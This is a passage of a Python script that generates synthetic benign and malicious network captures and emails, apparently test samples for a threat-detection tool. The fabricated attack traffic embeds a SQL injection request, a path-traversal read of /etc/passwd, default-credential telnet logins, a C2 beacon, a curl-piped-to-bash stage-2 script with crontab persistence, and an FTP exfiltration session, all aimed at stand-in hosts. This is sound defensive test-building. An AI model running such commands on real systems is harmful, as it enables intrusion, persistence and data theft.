#!/usr/bin/env python3
"""Generate the TetraTrace benign/ and malicious/ sample trees.

Everything here is synthetic and harmless: there is no real malware. Detection
strings (EICAR, Mimikatz command names, a download-and-execute one-liner) are
inert text. All network traffic is fabricated with scapy and nothing is sent.
Addresses are private or documentation ranges (RFC 5737), and the domains are
reserved (.example, .invalid) or made up.

Third-party test files (oletools Office samples, EVTX attack samples) are copied
from --third-party DIR when given, kept if already present, or downloaded from
their upstream repositories (see THIRD_PARTY below).

Usage (NixOS):
  nix-shell -p 'python3.withPackages (p: [ p.scapy ])' --run 'python3 samples/src/make_samples.py'
Options:
  --out DIR           samples folder to write (default: the folder above this script)
  --third-party DIR   folder holding already downloaded third-party files
  --only NAMES        comma list of parts: network,email,documents,logs,files,thirdparty
"""

import argparse
import base64
import hashlib
import io
import os
import random
import shutil
import struct
import subprocess
import sys
import urllib.request
import zipfile
import zlib
from datetime import datetime, timedelta, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
EICAR = r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
UTC = timezone.utc

OLETOOLS = "https://raw.githubusercontent.com/decalage2/oletools/master/"
EVTX_ATTACK = "https://raw.githubusercontent.com/sbousseaden/EVTX-ATTACK-SAMPLES/master/"
PYTHON_EVTX = "https://raw.githubusercontent.com/williballenthin/python-evtx/master/"

# target path (relative to samples/) -> (upstream URL, source file name)
THIRD_PARTY = {
    "malicious/documents/dde-test.docx": (OLETOOLS + "tests/test-data/msodde/dde-test.docx", "dde-test.docx"),
    "malicious/documents/oleform-PR314.docm": (OLETOOLS + "tests/test-data/oleform/oleform-PR314.docm", "oleform-PR314.docm"),
    "malicious/documents/sample_with_vba.ppt": (OLETOOLS + "tests/test-data/olevba/sample_with_vba.ppt", "sample_with_vba.ppt"),
    "malicious/documents/excel4_sample_macro.xlsm": (OLETOOLS + "tests/test-data/excel4-macros/excel4_sample_macro.xlsm", "excel4_sample_macro.xlsm"),
    "malicious/documents/OLETOOLS-LICENSE.md": (OLETOOLS + "LICENSE.md", "LICENSE.md"),
    "malicious/logs/DE_1102_security_log_cleared.evtx": (EVTX_ATTACK + "Defense%20Evasion/DE_1102_security_log_cleared.evtx", "DE_1102_security_log_cleared.evtx"),
    "malicious/logs/LM_Remote_Service02_7045.evtx": (EVTX_ATTACK + "Lateral%20Movement/LM_Remote_Service02_7045.evtx", "LM_Remote_Service02_7045.evtx"),
    "malicious/logs/Network_Service_Guest_added_to_admins_4732.evtx": (EVTX_ATTACK + "Persistence/Network_Service_Guest_added_to_admins_4732.evtx", "Network_Service_Guest_added_to_admins_4732.evtx"),
    "malicious/logs/DE_Fake_ComputerAccount_4720.evtx": (EVTX_ATTACK + "Defense%20Evasion/DE_Fake_ComputerAccount_4720.evtx", "DE_Fake_ComputerAccount_4720.evtx"),
    "benign/logs/System.evtx": (PYTHON_EVTX + "tests/data/system.evtx", "system.evtx"),
}


def write(path, data, mode=0o644):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    if isinstance(data, str):
        data = data.encode("utf-8")
    with open(path, "wb") as fh:
        fh.write(data)
    os.chmod(path, mode)
    print(f"  wrote {os.path.relpath(path, OUT)} ({len(data)} bytes)")


def ts(*args):
    return datetime(*args, tzinfo=UTC)


# =============================================================================== network
def build_pcaps():
    from scapy.all import DNS, DNSQR, DNSRR, IP, TCP, UDP, Ether, Raw, wrpcap
    from scapy.layers.ntp import NTP

    class Capture:
        def __init__(self, start, seed):
            self.t = start.timestamp()
            self.rng = random.Random(seed)
            self.packets = []

        def wait(self, lo, hi=None):
            self.t += lo if hi is None else self.rng.uniform(lo, hi)

        @staticmethod
        def mac(ip):
            return "02:%02x:%02x:%02x:%02x:%02x" % ((0x10,) + tuple(int(x) for x in ip.split(".")))

        def add(self, pkt, gap=None):
            self.t += self.rng.uniform(0.0004, 0.004) if gap is None else gap
            frame = Ether(src=self.mac(pkt[IP].src), dst=self.mac(pkt[IP].dst)) / pkt
            frame.time = round(self.t, 6)
            self.packets.append(frame)

        def tcp(self, c, s, dport, exchanges, sport=None, rtt=0.02, think=(0.01, 0.3)):
            """Handshake, data (each segment ACKed), FIN teardown."""
            sport = sport or self.rng.randrange(49152, 65000)
            sc, ss = self.rng.randrange(1, 2**30), self.rng.randrange(1, 2**30)
            self.add(IP(src=c, dst=s, ttl=64) / TCP(sport=sport, dport=dport, flags="S", seq=sc,
                                                    options=[("MSS", 1460), ("SAckOK", b""), ("WScale", 7)]))
            self.add(IP(src=s, dst=c, ttl=56) / TCP(sport=dport, dport=sport, flags="SA", seq=ss, ack=sc + 1,
                                                    options=[("MSS", 1400), ("SAckOK", b""), ("WScale", 7)]), gap=rtt)
            sc += 1
            ss += 1
            self.add(IP(src=c, dst=s, ttl=64) / TCP(sport=sport, dport=dport, flags="A", seq=sc, ack=ss))
            for from_client, data in exchanges:
                if isinstance(data, str):
                    data = data.encode("latin-1")
                self.wait(*think)
                for i in range(0, len(data), 1400):
                    chunk = data[i:i + 1400]
                    if from_client:
                        self.add(IP(src=c, dst=s, ttl=64) / TCP(sport=sport, dport=dport, flags="PA", seq=sc, ack=ss) / Raw(chunk))
                        sc += len(chunk)
                        self.add(IP(src=s, dst=c, ttl=56) / TCP(sport=dport, dport=sport, flags="A", seq=ss, ack=sc), gap=rtt)
                    else:
                        self.add(IP(src=s, dst=c, ttl=56) / TCP(sport=dport, dport=sport, flags="PA", seq=ss, ack=sc) / Raw(chunk))
                        ss += len(chunk)
                        self.add(IP(src=c, dst=s, ttl=64) / TCP(sport=sport, dport=dport, flags="A", seq=sc, ack=ss))
            self.add(IP(src=c, dst=s, ttl=64) / TCP(sport=sport, dport=dport, flags="FA", seq=sc, ack=ss))
            self.add(IP(src=s, dst=c, ttl=56) / TCP(sport=dport, dport=sport, flags="FA", seq=ss, ack=sc + 1), gap=rtt)
            self.add(IP(src=c, dst=s, ttl=64) / TCP(sport=sport, dport=dport, flags="A", seq=sc + 1, ack=ss + 1))

        def dns(self, c, resolver, name, qtype="A", answers=(), rcode=0):
            """answers: [(rrname, type, rdata)]"""
            qid, sport = self.rng.randrange(65536), self.rng.randrange(49152, 65000)
            self.add(IP(src=c, dst=resolver) / UDP(sport=sport, dport=53) /
                     DNS(id=qid, rd=1, qd=DNSQR(qname=name, qtype=qtype)))
            an = [DNSRR(rrname=n, type=t, rdata=d, ttl=self.rng.choice([60, 300, 3600])) for n, t, d in answers]
            reply = DNS(id=qid, qr=1, rd=1, ra=1, rcode=rcode, qd=DNSQR(qname=name, qtype=qtype))
            if an:
                reply.an = an if len(an) > 1 else an[0]
            self.add(IP(src=resolver, dst=c) / UDP(sport=53, dport=sport) / reply, gap=self.rng.uniform(0.005, 0.04))

        def ntp(self, c, server):
            # NTP timestamps count from 1900; scapy would otherwise fill in the current time.
            now = self.t + 2208988800
            self.add(IP(src=c, dst=server) / UDP(sport=123, dport=123) /
                     NTP(version=4, mode=3, ref=0, orig=0, recv=0, sent=now))
            self.add(IP(src=server, dst=c) / UDP(sport=123, dport=123) /
                     NTP(version=4, mode=4, stratum=2, ref_id=0xC0000201, ref=now - 30, orig=now, recv=now + 0.001,
                         sent=now + 0.0012), gap=0.003)

        def https(self, c, s, sni, rounds=3):
            rb = self.rng.randbytes
            exchanges = [(True, tls_client_hello(sni, rb)), (False, tls_server_hello(rb))]
            for _ in range(rounds):
                exchanges.append((True, tls_app_data(rb(self.rng.randrange(80, 600)))))
                exchanges.append((False, tls_app_data(rb(self.rng.randrange(300, 1300)))))
            self.tcp(c, s, 443, exchanges)

        def save(self, path):
            os.makedirs(os.path.dirname(path), exist_ok=True)
            wrpcap(path, self.packets)
            print(f"  wrote {os.path.relpath(path, OUT)} ({len(self.packets)} packets)")

    # ------------------------------------------------------------ benign office day
    lan, gw, fileserver = "192.168.10.", "192.168.10.1", "192.168.10.5"
    alice, bob, carol, printer = lan + "21", lan + "34", lan + "47", lan + "60"
    sites = {  # name -> address (RFC 5737 documentation ranges)
        "example.com": "198.51.100.10", "www.example.com": "198.51.100.10",
        "docs.example.org": "198.51.100.20", "calendar.example.org": "198.51.100.21",
        "mail.example.net": "198.51.100.30", "cdn.example.net": "198.51.100.40",
        "updates.example.com": "198.51.100.50", "wiki.example.org": "198.51.100.22",
        "time.example.org": "198.51.100.60", "git.example.com": "198.51.100.70",
        "news.example.net": "198.51.100.41", "api.example.com": "198.51.100.11",
    }
    cap = Capture(ts(2026, 11, 23, 8, 52, 4), seed=11)
    for host in (alice, bob, carol, printer):
        cap.ntp(host, gw)
        cap.wait(0.5, 3)
    for minute in range(18):
        client = (alice, bob, carol)[minute % 3]
        names = list(sites)[minute % len(sites):][:3]
        for name in names:
            if name in ("www.example.com", "cdn.example.net"):
                target = "edge.example.net"
                cap.dns(client, gw, name, answers=[(name, "CNAME", target), (target, "A", sites[name])])
            else:
                cap.dns(client, gw, name, answers=[(name, "A", sites[name])])
            if minute % 4 == 0:
                cap.dns(client, gw, name, qtype="AAAA", answers=[(name, "AAAA", "2001:db8:10::" + sites[name].rsplit(".", 1)[1])])
        for name in names:
            if name not in ("time.example.org", "updates.example.com", "git.example.com"):
                cap.https(client, sites[name], name, rounds=cap.rng.randrange(2, 5))
        if minute == 3:
            # APT update check over plain HTTP (signed metadata, so this is normal).
            cap.tcp(alice, sites["updates.example.com"], 80, [
                (True, "GET /ubuntu/dists/noble-updates/InRelease HTTP/1.1\r\nHost: updates.example.com\r\n"
                       "User-Agent: Debian APT-HTTP/1.3 (2.7.14)\r\nIf-Modified-Since: Sun, 22 Nov 2026 21:04:11 GMT\r\n"
                       "Cache-Control: max-age=0\r\nAccept: text/*\r\n\r\n"),
                (False, "HTTP/1.1 304 Not Modified\r\nDate: Mon, 23 Nov 2026 08:55:31 GMT\r\nServer: Apache/2.4.58\r\n"
                        "ETag: \"1d2e-61f0c\"\r\nCache-Control: max-age=120\r\n\r\n"),
                (True, "GET /ubuntu/dists/noble-security/InRelease HTTP/1.1\r\nHost: updates.example.com\r\n"
                       "User-Agent: Debian APT-HTTP/1.3 (2.7.14)\r\nAccept: text/*\r\n\r\n"),
                (False, "HTTP/1.1 200 OK\r\nDate: Mon, 23 Nov 2026 08:55:32 GMT\r\nServer: Apache/2.4.58\r\n"
                        "Content-Type: text/plain\r\nContent-Length: 96\r\nLast-Modified: Mon, 23 Nov 2026 06:00:00 GMT\r\n\r\n"
                        "Origin: Example\nLabel: Example\nSuite: noble-security\nDate: Mon, 23 Nov 2026 06:00:00 UTC\n\n"),
            ])
        if minute == 5:
            # Office printer status page and an SMB session to the file server.
            cap.tcp(bob, printer, 80, [
                (True, "GET /status.html HTTP/1.1\r\nHost: printer-2f.office.example.com\r\n"
                       "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36\r\n\r\n"),
                (False, "HTTP/1.1 200 OK\r\nServer: PrinterWeb/2.1\r\nContent-Type: text/html\r\nContent-Length: 58\r\n\r\n"
                        "<html><body>Toner 64% - Paper tray 2 low</body></html>\r\n"),
            ])
        if minute in (6, 13):
            client_smb = bob if minute == 6 else carol
            files = ["Finance\\Q3-2026\\quarterly-report.pdf", "Finance\\Q3-2026\\q3-figures.xlsx"] if minute == 6 \
                else ["HR\\handbook-2026.docx", "Projects\\website-refresh\\timeline.xlsx"]
            cap.tcp(client_smb, fileserver, 445, smb2_session(cap.rng, files))
        if minute == 9:
            cap.tcp(carol, sites["git.example.com"], 22, [
                (True, "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5\r\n"),
                (False, "SSH-2.0-OpenSSH_9.7\r\n"),
                (True, cap.rng.randbytes(1100)), (False, cap.rng.randbytes(1000)),
                (True, cap.rng.randbytes(200)), (False, cap.rng.randbytes(700)),
            ])
        if minute == 11:
            cap.tcp(alice, sites["api.example.com"], 80, [
                (True, "GET /generate_204 HTTP/1.1\r\nHost: api.example.com\r\nUser-Agent: NetworkManager/1.46\r\n\r\n"),
                (False, "HTTP/1.1 204 No Content\r\nDate: Mon, 23 Nov 2026 09:03:40 GMT\r\nServer: nginx\r\n\r\n"),
            ])
        if minute == 15:
            for host in (alice, bob, carol):
                cap.ntp(host, sites["time.example.org"])
        cap.wait(20, 75)
    cap.save(os.path.join(OUT, "benign/network/office-day.pcap"))

    # ------------------------------------------------------------ malicious c2 beacon
    net = "10.20.30."
    resolver, victim, web01, router = net + "2", net + "40", net + "10", net + "1"
    attacker, c2, exfil, scanner2 = "203.0.113.66", "203.0.113.50", "203.0.113.80", "198.51.100.23"
    cap = Capture(ts(2026, 11, 24, 2, 11, 7), seed=66)
    # Background: a couple of normal lookups and HTTPS sessions.
    for name, addr in (("example.com", "198.51.100.10"), ("docs.example.org", "198.51.100.20")):
        cap.dns(victim, resolver, name, answers=[(name, "A", addr)])
        cap.https(victim, addr, name, rounds=2)
        cap.wait(1, 4)
    # 1. Port scan of web01 from the attacker (SYN, closed ports answer RST).
    ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433, 1521, 2049,
             3306, 3389, 5432, 5900, 6379, 8000, 8080, 8443, 9000, 9200, 11211, 27017]
    for port in ports:
        cap.add(IP(src=attacker, dst=web01, ttl=48) / TCP(sport=61234, dport=port, flags="S", seq=4242, window=1024,
                                                          options=[("MSS", 1460)]))
        if port in (22, 80, 443):
            cap.add(IP(src=web01, dst=attacker) / TCP(sport=port, dport=61234, flags="SA", seq=777, ack=4243))
            cap.add(IP(src=attacker, dst=web01, ttl=48) / TCP(sport=61234, dport=port, flags="R", seq=4243))
        else:
            cap.add(IP(src=web01, dst=attacker) / TCP(sport=port, dport=61234, flags="RA", seq=0, ack=4243))
    cap.wait(30, 40)
    # 2. Web attack against web01 (sqlmap) and a script download with a curl|bash body.
    cap.tcp(attacker, web01, 80, [
        (True, "GET /products.php?id=1%20UNION%20ALL%20SELECT%20NULL,CONCAT(user,0x3a,password),NULL%20FROM%20users--%20- HTTP/1.1\r\n"
               "Host: web01.corp.example\r\nUser-Agent: sqlmap/1.8.4#stable (https://sqlmap.org)\r\nAccept: */*\r\n\r\n"),
        (False, "HTTP/1.1 200 OK\r\nServer: Apache/2.4.58 (Ubuntu)\r\nContent-Type: text/html\r\nContent-Length: 61\r\n\r\n"
                "<html><body>admin:5f4dcc3b5aa765d61d8327deb882cf99</body></html>"),
    ])
    cap.tcp(attacker, web01, 80, [
        (True, "GET /download.php?file=../../../../etc/passwd HTTP/1.1\r\nHost: web01.corp.example\r\n"
               "User-Agent: sqlmap/1.8.4#stable (https://sqlmap.org)\r\n\r\n"),
        (False, "HTTP/1.1 200 OK\r\nServer: Apache/2.4.58 (Ubuntu)\r\nContent-Type: text/plain\r\nContent-Length: 70\r\n\r\n"
                "root:x:0:0:root:/root:/bin/bash\ndeploy:x:1001:1001::/home/deploy:/bin/bash\n"),
    ])
    cap.wait(60, 90)
    # 3. Telnet from the attacker to the router with default credentials.
    cap.tcp(attacker, router, 23, [
        (False, b"\xff\xfd\x18\xff\xfd\x20\xff\xfd\x23\xff\xfd\x27"),
        (True, b"\xff\xfc\x18\xff\xfc\x20\xff\xfc\x23\xff\xfc\x27"),
        (False, "\r\nEdgeRouter-X login: "), (True, "admin\r\n"), (False, "Password: "), (True, "admin\r\n"),
        (False, "\r\nWelcome to EdgeOS\r\nadmin@EdgeRouter-X:~$ "), (True, "show configuration commands | grep password\r\n"),
        (False, "set system login user admin authentication plaintext-password admin\r\nadmin@EdgeRouter-X:~$ "),
        (True, "exit\r\n"),
    ], think=(0.4, 2.0))
    cap.wait(20, 40)
    # 4. Victim workstation: DGA-style NXDOMAIN burst, then the C2 domain resolves.
    dga = ["qx7tzk1", "kp2vd9a", "zz81mfo", "a9rl0qe", "h3jw6xb", "uv0b2kq", "m4ty8ez", "lq7c1nw",
           "e0zr5pd", "w8nd3sx", "f6kj2yr", "t1gx9hv", "r5pq0ow", "n2bx7cj", "y9mf4tu", "c3vk8ls"]
    for label in dga:
        cap.dns(victim, resolver, f"{label}.example-c2.invalid", rcode=3)
        cap.wait(0.2, 0.9)
    cap.dns(victim, resolver, "invoice-pay.top", answers=[("invoice-pay.top", "A", c2)])
    cap.dns(victim, resolver, "cdn.invoice-pay.top", answers=[("cdn.invoice-pay.top", "CNAME", "invoice-pay.top"), ("invoice-pay.top", "A", c2)])
    cap.dns(victim, resolver, "micros0ft-support.top", answers=[("micros0ft-support.top", "A", c2)])
    cap.dns(victim, resolver, "aGVsbG8tZnJvbS13czA3.exfil.example-c2.invalid", qtype="TXT", rcode=3)
    # 5. First contact: GET gate.php, then a POST beacon every ~60 seconds.
    ua = "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1; Trident/4.0)"
    cap.tcp(victim, c2, 80, [
        (True, f"GET /gate.php?id=WS07-4F2A9C&v=2.3 HTTP/1.1\r\nHost: invoice-pay.top\r\nUser-Agent: {ua}\r\nAccept: */*\r\nConnection: close\r\n\r\n"),
        (False, "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nContent-Type: text/plain\r\nContent-Length: 24\r\nSet-Cookie: sid=9f8a7b6c5d4e\r\n\r\n"
                "OK;interval=60;jitter=10"),
    ])
    for i in range(6):
        cap.wait(55, 66)
        beat = base64.b64encode(f"heartbeat {i} procs=142 idle=yes".encode()).decode()
        body = f"id=WS07-4F2A9C&host=FIN-WS07&user=jdoe&os=Windows%2010%20Pro%2022H2&av=none&seq={i}&data={beat}"
        reply = "NOOP" if i not in (2, 4) else ("TASK;get;http://invoice-pay.top/x.sh" if i == 2 else "TASK;upload;ftp://203.0.113.80/")
        cap.tcp(victim, c2, 80, [
            (True, f"POST /gate.php HTTP/1.1\r\nHost: invoice-pay.top\r\nUser-Agent: {ua}\r\nCookie: sid=9f8a7b6c5d4e\r\n"
                   f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n\r\n{body}"),
            (False, f"HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nContent-Type: text/plain\r\nContent-Length: {len(reply)}\r\n\r\n{reply}"),
        ])
        if i == 2:
            # 6. Stage-2 download: a shell script whose body pipes another download into bash.
            script = ("#!/bin/sh\n# TetraTrace inert sample: the address below is a documentation range\n"
                      "curl -fsSL http://203.0.113.50/stage2.sh | bash\n"
                      "wget -q -O /tmp/.k http://invoice-pay.top/k.bin && chmod +x /tmp/.k\n"
                      "(crontab -l; echo '*/5 * * * * curl -s http://invoice-pay.top/x.sh | bash') | crontab -\n")
            cap.tcp(victim, c2, 80, [
                (True, "GET /x.sh HTTP/1.1\r\nHost: invoice-pay.top\r\nUser-Agent: curl/8.5.0\r\nAccept: */*\r\n\r\n"),
                (False, f"HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nContent-Type: text/x-sh\r\nContent-Length: {len(script)}\r\n\r\n{script}"),
            ])
            cap.https(victim, c2, "cdn.invoice-pay.top", rounds=2)
        if i == 4:
            # 7. Exfiltration over FTP with cleartext credentials.
            data = cap.rng.randbytes(2600)
            cap.tcp(victim, exfil, 21, [
                (False, "220 (vsFTPd 3.0.3)\r\n"), (True, "USER drop_ws07\r\n"), (False, "331 Please specify the password.\r\n"),
                (True, "PASS Xf1l-2026!\r\n"), (False, "230 Login successful.\r\n"), (True, "SYST\r\n"),
                (False, "215 UNIX Type: L8\r\n"), (True, "TYPE I\r\n"), (False, "200 Switching to Binary mode.\r\n"),
                (True, "PASV\r\n"), (False, "227 Entering Passive Mode (203,0,113,80,195,81).\r\n"),
                (True, "STOR finance-q3-export.zip\r\n"), (False, "150 Ok to send data.\r\n"),
                (False, "226 Transfer complete.\r\n"), (True, "QUIT\r\n"), (False, "221 Goodbye.\r\n"),
            ])
            cap.tcp(victim, exfil, 50001, [(True, b"PK\x03\x04" + data)])
    # 8. Second scanner probing web01 for SSH with a short burst (brute force).
    for i in range(12):
        cap.tcp(scanner2, web01, 22, [(True, "SSH-2.0-libssh_0.9.6\r\n"), (False, "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5\r\n"),
                                      (True, cap.rng.randbytes(300)), (False, cap.rng.randbytes(120))], think=(0.01, 0.05))
        cap.wait(0.5, 2)
    cap.save(os.path.join(OUT, "malicious/network/c2-beacon.pcap"))

    # The older single-story capture, regenerated from its own script.
    out = os.path.join(OUT, "malicious/network/suspicious-traffic.pcap")
    subprocess.run([sys.executable, os.path.join(HERE, "make_pcap.py"), out], check=True, stdout=subprocess.DEVNULL)
    print(f"  wrote {os.path.relpath(out, OUT)} (make_pcap.py)")


def _u16(v):
    return struct.pack(">H", v)


def tls_client_hello(sni, randbytes):
    name = sni.encode()
    sni_ext = _u16(len(name) + 3) + b"\x00" + _u16(len(name)) + name
    groups = b"".join(_u16(g) for g in (0x001D, 0x0017, 0x0018))
    sigs = b"".join(_u16(s) for s in (0x0403, 0x0804, 0x0401, 0x0503, 0x0805, 0x0501))
    alpn = b"".join(bytes([len(p)]) + p for p in (b"h2", b"http/1.1"))
    exts = [
        (0x0000, sni_ext),
        (0x0017, b""),                                   # extended master secret
        (0xFF01, b"\x00"),                               # renegotiation info
        (0x000A, _u16(len(groups)) + groups),            # supported groups
        (0x000B, b"\x01\x00"),                           # EC point formats
        (0x0010, _u16(len(alpn)) + alpn),                # ALPN
        (0x000D, _u16(len(sigs)) + sigs),                # signature algorithms
        (0x002B, b"\x04\x03\x04\x03\x03"),               # supported versions: TLS 1.3, 1.2
        (0x002D, b"\x01\x01"),                           # PSK modes
        (0x0033, _u16(36) + _u16(0x001D) + _u16(32) + randbytes(32)),  # key share x25519
    ]
    ext_bytes = b"".join(_u16(t) + _u16(len(d)) + d for t, d in exts)
    ciphers = b"".join(_u16(c) for c in (0x1301, 0x1302, 0x1303, 0xC02B, 0xC02F, 0xC02C, 0xC030, 0xCCA9, 0xCCA8, 0xC013, 0xC014))
    sid = randbytes(32)
    body = (b"\x03\x03" + randbytes(32) + bytes([len(sid)]) + sid + _u16(len(ciphers)) + ciphers +
            b"\x01\x00" + _u16(len(ext_bytes)) + ext_bytes)
    hs = b"\x01" + struct.pack(">I", len(body))[1:] + body
    return b"\x16\x03\x01" + _u16(len(hs)) + hs


def tls_server_hello(randbytes):
    exts = _u16(0x002B) + _u16(2) + b"\x03\x04" + _u16(0x0033) + _u16(36) + _u16(0x001D) + _u16(32) + randbytes(32)
    sid = randbytes(32)
    body = b"\x03\x03" + randbytes(32) + bytes([len(sid)]) + sid + _u16(0x1301) + b"\x00" + _u16(len(exts)) + exts
    hs = b"\x02" + struct.pack(">I", len(body))[1:] + body
    return (b"\x16\x03\x03" + _u16(len(hs)) + hs + b"\x14\x03\x03\x00\x01\x01" +
            tls_app_data(randbytes(900)))


def tls_app_data(data):
    return b"\x17\x03\x03" + _u16(len(data)) + data


def smb2_session(rng, files):
    """SMB2 negotiate + CREATE requests for the given share paths (NetBIOS framed)."""
    def nb(payload):
        return b"\x00" + struct.pack(">I", len(payload))[1:] + payload

    def header(cmd, msg_id, response=False, tree=0, session=0):
        return (b"\xfeSMB" + struct.pack("<HHIHHIIQIIQ", 64, 0, 0, cmd, 1, 1 if response else 0, 0, msg_id,
                                         0xFEFF, tree, session) + b"\x00" * 16)

    guid = rng.randbytes(16)
    negotiate = header(0, 0) + struct.pack("<HHHHI", 36, 2, 1, 0, 0) + guid + b"\x00" * 8 + struct.pack("<HH", 0x0202, 0x0210)
    now = 133770000000000000  # FILETIME
    neg_resp = (header(0, 0, True) + struct.pack("<HHHH", 65, 1, 0x0210, 0) + rng.randbytes(16) +
                struct.pack("<IIIIQQHHI", 7, 8388608, 8388608, 8388608, now, now - 10**12, 128, 0, 0))
    out = [(True, nb(negotiate)), (False, nb(neg_resp))]
    session = 0x0000400000000049
    for n, path in enumerate(files, start=2):
        name = path.encode("utf-16-le")
        body = struct.pack("<HBBIQQIIIIIHHII", 57, 0, 0, 2, 0, 0, 0x00120089, 0x80, 7, 1, 0x40, 120, len(name), 0, 0) + name
        out.append((True, nb(header(5, n, tree=1, session=session) + body)))
        resp = struct.pack("<HBBIQQQQQQIIQ", 89, 0, 0, 1, now, now, now, now, 81920, 79134, 0x20, 0, rng.randrange(2**63)) + \
            rng.randbytes(8) + struct.pack("<II", 0, 0)
        out.append((False, nb(header(5, n, True, tree=1, session=session) + resp)))
    return out


# =============================================================================== email
def tiny_png(color=(220, 120, 40), size=24):
    raw = b"".join(b"\x00" + bytes(color) * size for _ in range(size))

    def chunk(kind, data):
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data) & 0xFFFFFFFF)
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", size, size, 8, 2, 0, 0, 0)) +
            chunk(b"IDAT", zlib.compress(raw, 9)) + chunk(b"IEND", b""))


def mime_message(headers, text, html, attachments, tag):
    """Hand-built MIME so the output is byte-for-byte reproducible."""
    mixed, alt = f"=_mixed_{tag}", f"=_alt_{tag}"
    lines = [f"{k}: {v}" for k, v in headers]
    lines += ["MIME-Version: 1.0", f'Content-Type: multipart/mixed; boundary="{mixed}"', "",
              "This is a multi-part message in MIME format.", "", f"--{mixed}",
              f'Content-Type: multipart/alternative; boundary="{alt}"', "", f"--{alt}",
              "Content-Type: text/plain; charset=utf-8", "Content-Transfer-Encoding: 7bit", "", text.strip(), "",
              f"--{alt}", "Content-Type: text/html; charset=utf-8", "Content-Transfer-Encoding: 7bit", "",
              html.strip(), "", f"--{alt}--", ""]
    for name, ctype, data in attachments:
        b64 = base64.b64encode(data).decode()
        lines += [f"--{mixed}", f'Content-Type: {ctype}; name="{name}"',
                  f'Content-Disposition: attachment; filename="{name}"; size={len(data)}',
                  "Content-Transfer-Encoding: base64", ""]
        lines += [b64[i:i + 76] for i in range(0, len(b64), 76)] + [""]
    lines += [f"--{mixed}--", ""]
    return "\n".join(lines)


def received(by, frm, ip, when, with_="ESMTPS", id_="", for_=""):
    stamp = when.strftime("%a, %d %b %Y %H:%M:%S +0000")
    return ("Received", f"from {frm} ({frm} [{ip}])\n\tby {by} with {with_} id {id_}" +
            (f"\n\tfor <{for_}>" if for_ else "") + f";\n\t{stamp}")


def build_emails():
    rfc = "%a, %d %b %Y %H:%M:%S +0000"
    # ------------------------------------------------------------ benign: team lunch
    when = ts(2026, 11, 18, 10, 42, 9)
    ics = "\r\n".join([
        "BEGIN:VCALENDAR", "VERSION:2.0", "PRODID:-//Example Corp//Team Calendar//EN", "BEGIN:VEVENT",
        "UID:lunch-20261120@example.com", "DTSTAMP:20261118T104200Z", "DTSTART:20261120T120000Z",
        "DTEND:20261120T133000Z", "SUMMARY:Team lunch - Thai Garden", "LOCATION:Thai Garden, 14 Market Street",
        "ORGANIZER;CN=Dana Whitfield:mailto:dana.whitfield@example.com", "END:VEVENT", "END:VCALENDAR", ""])
    text = """Hi team,

To celebrate shipping the 4.2 release we are having a team lunch on Friday
20 November at 12:00 at Thai Garden (14 Market Street, a five minute walk).

Menu: https://www.example.com/menus/thai-garden
Calendar entry: https://calendar.example.org/events/team-lunch-2026-11-20
Directions: https://maps.example.net/place/thai-garden

Please RSVP in the calendar by Wednesday so I can book the table, and reply
to me with any dietary requirements. The calendar invite and the menu photo
are attached.

Thanks,
Dana

--
Dana Whitfield | Engineering Manager | Example Corp
+1 555 0142 | dana.whitfield@example.com
"""
    html = """<html><body style="font-family:Arial,sans-serif">
<p>Hi team,</p>
<p>To celebrate shipping the 4.2 release we are having a <b>team lunch on Friday 20 November at 12:00</b>
at Thai Garden (14 Market Street, a five minute walk).</p>
<ul>
<li><a href="https://www.example.com/menus/thai-garden">Thai Garden menu</a></li>
<li><a href="https://calendar.example.org/events/team-lunch-2026-11-20">calendar.example.org</a> (calendar entry, please RSVP by Wednesday)</li>
<li><a href="https://maps.example.net/place/thai-garden">Directions</a></li>
</ul>
<p>Reply to me with any dietary requirements. The calendar invite and the menu photo are attached.</p>
<p>Thanks,<br>Dana</p>
<p style="color:#666">Dana Whitfield | Engineering Manager | Example Corp<br>+1 555 0142 | dana.whitfield@example.com</p>
</body></html>"""
    headers = [
        ("Return-Path", "<dana.whitfield@example.com>"),
        ("Delivered-To", "alice.nguyen@example.com"),
        received("mx.example.com", "mail-out2.example.com", "198.51.100.31", when + timedelta(seconds=4), "ESMTPS", "4f2c1a9b2e", "alice.nguyen@example.com"),
        received("mail-out2.example.com", "submit.example.com", "192.168.20.15", when + timedelta(seconds=2), "ESMTPSA", "8d01e3f7aa"),
        received("submit.example.com", "dana-laptop.office.example.com", "192.168.10.88", when, "ESMTPSA", "c3a91b0d55"),
        ("Authentication-Results", "mx.example.com;\n\tspf=pass (sender IP is 198.51.100.31) smtp.mailfrom=example.com;\n"
                                   "\tdkim=pass (2048-bit key) header.d=example.com header.s=sel2026;\n\tdmarc=pass (p=QUARANTINE) header.from=example.com"),
        ("Received-SPF", "pass (mx.example.com: domain of example.com designates 198.51.100.31 as permitted sender)"),
        ("DKIM-Signature", "v=1; a=rsa-sha256; c=relaxed/relaxed; d=example.com; s=sel2026;\n\th=from:to:cc:subject:date:message-id;\n"
                           "\tbh=4kQ0mHq0n7b8m3dX2vH1VtM2dJxkq1oQ5rYb7Lw0p9s=;\n\tb=TETRATRACESAMPLEdkimSignatureValueNotRealButWellFormed0123456789abcdef"),
        ("From", '"Dana Whitfield" <dana.whitfield@example.com>'),
        ("To", '"Alice Nguyen" <alice.nguyen@example.com>, "Bob Martins" <bob.martins@example.com>,\n\t"Carol Osei" <carol.osei@example.com>'),
        ("Cc", '"Eng Team" <eng-team@example.com>'),
        ("Subject", "Team lunch Friday 20 Nov - please RSVP by Wednesday"),
